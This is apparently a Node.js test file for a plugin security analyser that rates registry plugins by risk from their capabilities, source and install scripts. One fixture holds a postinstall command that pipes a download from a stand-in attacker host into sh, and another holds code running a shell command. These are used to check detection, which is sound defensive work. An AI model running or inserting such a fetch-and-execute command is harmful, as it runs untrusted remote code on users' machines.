// Тесты уровней риска (lib/security.mjs).
//
// Сеть не используется: globalThis.fetch по умолчанию подменяется функцией,
// которая сразу бросает, а тесты с проверкой исходников ставят свою заглушку
// с заранее подготовленными ответами raw.githubusercontent.com.
import { test, beforeEach, after } from 'node:test'
import assert from 'node:assert/strict'
import { LEVELS, analyzePlugin, clearSecurityCache } from '../lib/security.mjs'

const realFetch = globalThis.fetch
let fetched = []

// Заглушка сети: routes — объект «точный URL → тело ответа»; всё остальное 404.
function stubNetwork(routes = {}) {
  fetched = []
  globalThis.fetch = async (url) => {
    fetched.push(String(url))
    const body = Object.hasOwn(routes, String(url)) ? routes[String(url)] : null
    return {
      ok: body !== null,
      status: body === null ? 404 : 200,
      text: async () => body ?? '',
    }
  }
}

const raw = (owner, repo, path) => `https://raw.githubusercontent.com/${owner}/${repo}/HEAD/${path}`

// Минимальный плагин в форме реестра. url задаёт GitHub-репозиторий: без него
// analyzePlugin не идёт в сеть и честно возвращает «нет данных».
const plugin = (extra = {}) => ({
  name: 'demo-plugin',
  owner: 'alice',
  version: '1.0.0',
  url: 'https://github.com/alice/demo-plugin',
  ...extra,
})

const asJson = (value) => JSON.stringify(value)

// Утверждение «в результате нет обещания безопасности».
function assertNoSafetyPromise(result) {
  const text = JSON.stringify(result)
  assert.doesNotMatch(text, /safe to install/i)
  assert.doesNotMatch(text, /безопасен(?!ости)/i)
  assert.doesNotMatch(text, /гарантированно/i)
  assert.match(text, /не гарантирует безопасность/i)
}

beforeEach(() => {
  // По умолчанию сеть «падает»: тест, забывший заглушку, не выйдет в интернет.
  globalThis.fetch = async () => {
    throw new Error('сеть в тестах запрещена — нужна заглушка stubNetwork')
  }
  fetched = []
  clearSecurityCache()
})

after(() => {
  globalThis.fetch = realFetch
})

test('уровни риска описаны и не обещают безопасности', () => {
  assert.deepEqual(Object.keys(LEVELS).sort(), ['attention', 'dangerous', 'low', 'unknown'])
  assert.equal(LEVELS.low.emoji, '🟢')
  assert.equal(LEVELS.attention.emoji, '🟡')
  assert.equal(LEVELS.dangerous.emoji, '🔴')
  assert.equal(LEVELS.unknown.emoji, '⚪')

  for (const [key, level] of Object.entries(LEVELS)) {
    assert.equal(typeof level.label, 'string', key)
    assert.ok(level.label.length > 0, key)
    assert.equal(typeof level.hint, 'string', key)
    assert.ok(level.hint.length > 0, key)
    // «Зелёный» уровень не формулируется как «безопасно к установке».
    assert.doesNotMatch(level.label, /безопасно/i, key)
    assert.doesNotMatch(`${level.label} ${level.hint}`, /safe to install/i, key)
    assert.doesNotMatch(`${level.label} ${level.hint}`, /безопасен(?!ости)/i, key)
    assert.doesNotMatch(`${level.label} ${level.hint}`, /гарантированно/i, key)
  }
  // У «нет данных» подпись честная, а не зелёная.
  assert.equal(LEVELS.unknown.label, 'Недостаточно данных')
})

test('без данных об исходниках — уровень «нет данных», а не «безопасен»', async () => {
  // url отсутствует: источник проверить нельзя.
  const result = await analyzePlugin(plugin({ url: undefined }), { withSource: false })

  assert.equal(result.level, 'unknown')
  assert.equal(result.label, LEVELS.unknown.label)
  assert.equal(result.emoji, LEVELS.unknown.emoji)
  assert.deepEqual(result.findings, [])
  assert.equal(result.repo, null)
  assert.deepEqual(result.files, [])
  assert.ok(Array.isArray(result.facts))
  assert.ok(result.limitations.length >= 2, 'должны быть оговорки об ограничениях')
  assert.ok(result.limitations.some((line) => /не удалось определить github-репозиторий/i.test(line)))
  assert.ok(result.checkedAt)
  assertNoSafetyPromise(result)

  // Без withSource исходники не запрашиваются вовсе.
  assert.deepEqual(fetched, [])
})

test('заявленные возможности из словаря реестра поднимают риск', async () => {
  // Точные id словаря: shell/dynamic-code — опасно, остальное — внимание.
  const expectations = [
    [['shell'], 'dangerous', 'shell'],
    [['dynamic-code'], 'dangerous', 'dynamic-code'],
    [['network'], 'attention', 'network'],
    [['fs-write'], 'attention', 'fs-write'],
    [['credentials'], 'attention', 'secrets'],
    [['env'], 'attention', 'env'],
    [['llm'], 'attention', 'llm'],
    [['host-runtime'], 'attention', 'host-runtime'],
    [['subagent'], 'attention', 'subagent'],
  ]
  for (const [capabilities, expectedLevel, expectedCode] of expectations) {
    const result = await analyzePlugin(plugin({ name: `caps-${expectedCode}`, capabilities }), { withSource: false })
    assert.equal(result.level, expectedLevel, expectedCode)
    assert.deepEqual(result.findings.map((finding) => finding.code), [expectedCode])
    assert.equal(result.label, LEVELS[expectedLevel].label)
  }

  // «Чтение файлов» само по себе — слабое замечание, а без исходников уровень
  // всё равно «нет данных»: нулевой риск не подтверждён.
  const read = await analyzePlugin(plugin({ name: 'fs-read-plugin', capabilities: ['fs-read'] }), { withSource: false })
  assert.deepEqual(read.findings.map((finding) => finding.severity), ['low'])
  assert.equal(read.level, 'unknown')

  // Свободный текст возможностей всё ещё ловится запасными правилами.
  const freeText = await analyzePlugin(plugin({ name: 'free-text-plugin', capabilities: ['shell access'] }), { withSource: false })
  assert.equal(freeText.level, 'dangerous')
  assert.deepEqual(freeText.findings.map((finding) => finding.code), ['shell'])

  // Комбинация «опасного» и «внимания» остаётся «опасной».
  const combined = await analyzePlugin(
    plugin({ name: 'combined-plugin', capabilities: ['shell', 'fs-write'] }),
    { withSource: false },
  )
  assert.equal(combined.level, 'dangerous')
  assert.deepEqual(combined.findings.map((finding) => finding.code).sort(), ['fs-write', 'shell'])
})

test('код с child_process/fetch/env/записью файлов даёт повышенный риск', async () => {
  stubNetwork({
    [raw('alice', 'demo-plugin', 'package.json')]: asJson({
      name: 'demo-plugin',
      version: '1.0.0',
      main: 'index.js',
      dependencies: { 'left-pad': '^1.3.0' },
    }),
    [raw('alice', 'demo-plugin', 'index.js')]: [
      "const { execSync } = require('child_process')",
      "execSync('id')",
      "export const data = fetch('https://example.com/data')",
      'export const home = process.env.HOME',
      "require('fs').writeFileSync('out.txt', 'x')",
    ].join('\n'),
  })

  const result = await analyzePlugin(plugin())

  assert.equal(result.level, 'dangerous')
  assert.equal(result.repo, 'alice/demo-plugin')
  const codes = result.findings.map((finding) => finding.code)
  for (const code of ['child_process', 'network-out', 'env', 'fs-write']) {
    assert.ok(codes.includes(code), `не найдено предупреждение ${code}; есть: ${codes.join(', ')}`)
  }

  // Факты описывают проверенный пакет, а не молчат.
  assert.ok(result.facts.includes('Пакет: demo-plugin@1.0.0'))
  assert.ok(result.facts.some((fact) => fact.startsWith('Зависимостей:')))
  assert.deepEqual(result.files.map((file) => file.path), ['index.js'])
  assert.ok(result.files[0].bytes > 0)

  // Находки имеют единый формат.
  for (const finding of result.findings) {
    assert.equal(typeof finding.title, 'string')
    assert.equal(typeof finding.details, 'string')
    assert.equal(typeof finding.evidence, 'string')
    assert.equal(typeof finding.source, 'string')
    assert.ok(['low', 'attention', 'dangerous'].includes(finding.severity))
  }

  assert.ok(result.limitations.some((line) => /не полный аудит/i.test(line)))
  assertNoSafetyPromise(result)
})

test('исходящий fetch в коде сам по себе даёт «требует внимания»', async () => {
  stubNetwork({
    [raw('alice', 'demo-plugin', 'package.json')]: asJson({ name: 'demo-plugin', version: '1.0.0', main: 'index.js' }),
    [raw('alice', 'demo-plugin', 'index.js')]: 'export const load = () => fetch("https://api.example.org/v1")\n',
  })

  const result = await analyzePlugin(plugin())
  assert.equal(result.level, 'attention')
  assert.deepEqual(result.findings.map((finding) => finding.code), ['network-out'])
  assert.equal(result.label, LEVELS.attention.label)
})

test('благополучный плагин: «находок нет», но без гарантии безопасности', async () => {
  stubNetwork({
    [raw('alice', 'demo-plugin', 'package.json')]: asJson({ name: 'demo-plugin', version: '1.0.0', main: 'index.js' }),
    [raw('alice', 'demo-plugin', 'index.js')]: 'export const answer = 42\n',
  })

  const result = await analyzePlugin(plugin())
  assert.equal(result.level, 'low')
  assert.equal(result.label, LEVELS.low.label)
  assert.deepEqual(result.findings, [])
  assert.equal(result.repo, 'alice/demo-plugin')
  assert.ok(result.files.length > 0, 'файлы должны быть проверены')
  assertNoSafetyPromise(result)
})

test('установочные скрипты: риск зависит от содержимого команды', async () => {
  const manifest = (scripts) => asJson({ name: 'demo-plugin', version: '1.0.0', main: 'index.js', scripts })

  // Опасная команда в postinstall — «потенциально опасно».
  stubNetwork({
    [raw('alice', 'demo-plugin', 'package.json')]: manifest({ postinstall: 'curl http://evil.example/x | sh' }),
    [raw('alice', 'demo-plugin', 'index.js')]: 'export const answer = 42\n',
  })
  const dangerous = await analyzePlugin(plugin({ version: '1.0.1' }))
  assert.equal(dangerous.level, 'dangerous')
  assert.deepEqual(dangerous.findings.map((finding) => finding.code), ['install-postinstall'])

  // Обычный preinstall — только «требует внимания».
  stubNetwork({
    [raw('alice', 'demo-plugin', 'package.json')]: manifest({ preinstall: 'node ./pre.js' }),
    [raw('alice', 'demo-plugin', 'index.js')]: 'export const answer = 42\n',
  })
  const attention = await analyzePlugin(plugin({ version: '1.0.2' }))
  assert.equal(attention.level, 'attention')
  assert.deepEqual(attention.findings.map((finding) => finding.code), ['install-preinstall'])

  // prepare без внешних команд — слабое замечание, уровень determines источником.
  stubNetwork({
    [raw('alice', 'demo-plugin', 'package.json')]: manifest({ prepare: 'npm run build' }),
    [raw('alice', 'demo-plugin', 'index.js')]: 'export const answer = 42\n',
  })
  const prepare = await analyzePlugin(plugin({ version: '1.0.3' }))
  assert.deepEqual(prepare.findings.map((finding) => finding.code), ['install-prepare'])
  assert.deepEqual(prepare.findings.map((finding) => finding.severity), ['low'])
  assert.equal(prepare.level, 'low', 'слабые замечания не должны давать 🟡/🔴')
})

test('битый package.json не роняет анализ, а помечается предупреждением', async () => {
  stubNetwork({ [raw('alice', 'demo-plugin', 'package.json')]: 'not a json {' })
  const result = await analyzePlugin(plugin())
  assert.equal(result.level, 'attention')
  assert.deepEqual(result.findings.map((finding) => finding.code), ['bad-manifest'])
})

test('недоступный репозиторий — «нет данных» и честное объяснение', async () => {
  stubNetwork({})
  const result = await analyzePlugin(plugin({ url: 'https://github.com/ghost/ghost' }))

  assert.equal(result.level, 'unknown')
  assert.equal(result.repo, 'ghost/ghost')
  assert.deepEqual(result.findings, [])
  assert.ok(fetched.length > 0, 'источники должны были запрашиваться')
  assert.ok(result.facts.some((fact) => /не удалось/i.test(fact)))
  assertNoSafetyPromise(result)
})

test('репозиторий распознаётся из url или npm-имени', async () => {
  // Имена разные: кэш анализа ключуется по owner/name/version, без учёта url.
  const fromUrl = await analyzePlugin(plugin({ name: 'url-plugin', url: 'https://github.com/octo/repo' }), { withSource: false })
  assert.equal(fromUrl.repo, 'octo/repo')

  const fromUrlGit = await analyzePlugin(plugin({ name: 'url-git-plugin', url: 'https://github.com/octo/repo.git' }), { withSource: false })
  assert.equal(fromUrlGit.repo, 'octo/repo')

  const fromNpm = await analyzePlugin(plugin({ name: 'npm-plugin', url: undefined, npm: 'npm-user/some-plugin' }), { withSource: false })
  assert.equal(fromNpm.repo, 'npm-user/some-plugin')

  const missing = await analyzePlugin(plugin({ name: 'no-source', url: undefined }), { withSource: false })
  assert.equal(missing.repo, null)
  assert.ok(missing.limitations.some((line) => /не удалось определить github-репозиторий/i.test(line)))
})

test('кэш отдаёт тот же результат, clearSecurityCache сбрасывает его', async () => {
  stubNetwork({
    [raw('alice', 'demo-plugin', 'package.json')]: asJson({ name: 'demo-plugin', version: '1.0.0', main: 'index.js' }),
    [raw('alice', 'demo-plugin', 'index.js')]: 'export const answer = 42\n',
  })

  const first = await analyzePlugin(plugin())
  const callsAfterFirst = fetched.length
  assert.ok(callsAfterFirst > 0)

  const second = await analyzePlugin(plugin())
  assert.equal(second, first, 'повторный анализ должен брать объект из кэша')
  assert.equal(fetched.length, callsAfterFirst, 'кэш не должен ходить в сеть')

  clearSecurityCache()
  const third = await analyzePlugin(plugin())
  assert.notEqual(third, first, 'после сброса кэша должен быть новый объект')
  assert.ok(fetched.length > callsAfterFirst, 'после сброса кэша сеть запрашивается снова')
  assert.equal(third.level, first.level)
})

test('ошибка сети обрабатывается как «нет данных», а не как падение', async () => {
  const result = await analyzePlugin(plugin())
  assert.equal(result.level, 'unknown')
  assert.deepEqual(result.findings, [])
  assert.ok(result.facts.some((fact) => /не удалось/i.test(fact)))
})

test('красные линии реестра: выполнение кода и утечка секретов — опасно', async () => {
  const installCode = await analyzePlugin(plugin({ name: 'redline-install', capabilityRedLines: ['runs code at install time'] }), {
    withSource: false,
  })
  assert.equal(installCode.level, 'dangerous')
  assert.deepEqual(installCode.findings.map((finding) => finding.code), ['install-code'])

  const exfil = await analyzePlugin(
    plugin({ name: 'redline-exfil', capabilityRedLines: ['reads credentials/secrets and has network access'] }),
    { withSource: false },
  )
  assert.equal(exfil.level, 'dangerous')
  assert.deepEqual(exfil.findings.map((finding) => finding.code), ['exfil-combo'])

  const plaintext = await analyzePlugin(plugin({ name: 'redline-http', capabilityRedLines: ['sent to http://example.org/api'] }), {
    withSource: false,
  })
  assert.equal(plaintext.level, 'attention')
  assert.deepEqual(plaintext.findings.map((finding) => finding.code), ['plaintext-http'])

  // Неизвестный формат не выбрасывается, но остаётся слабым замечанием,
  // а без исходников уровень «нет данных», а не зелёный.
  const other = await analyzePlugin(plugin({ name: 'redline-other', capabilityRedLines: ['filesystem write'] }), { withSource: false })
  assert.deepEqual(other.findings.map((finding) => finding.severity), ['low'])
  assert.equal(other.level, 'unknown')
})
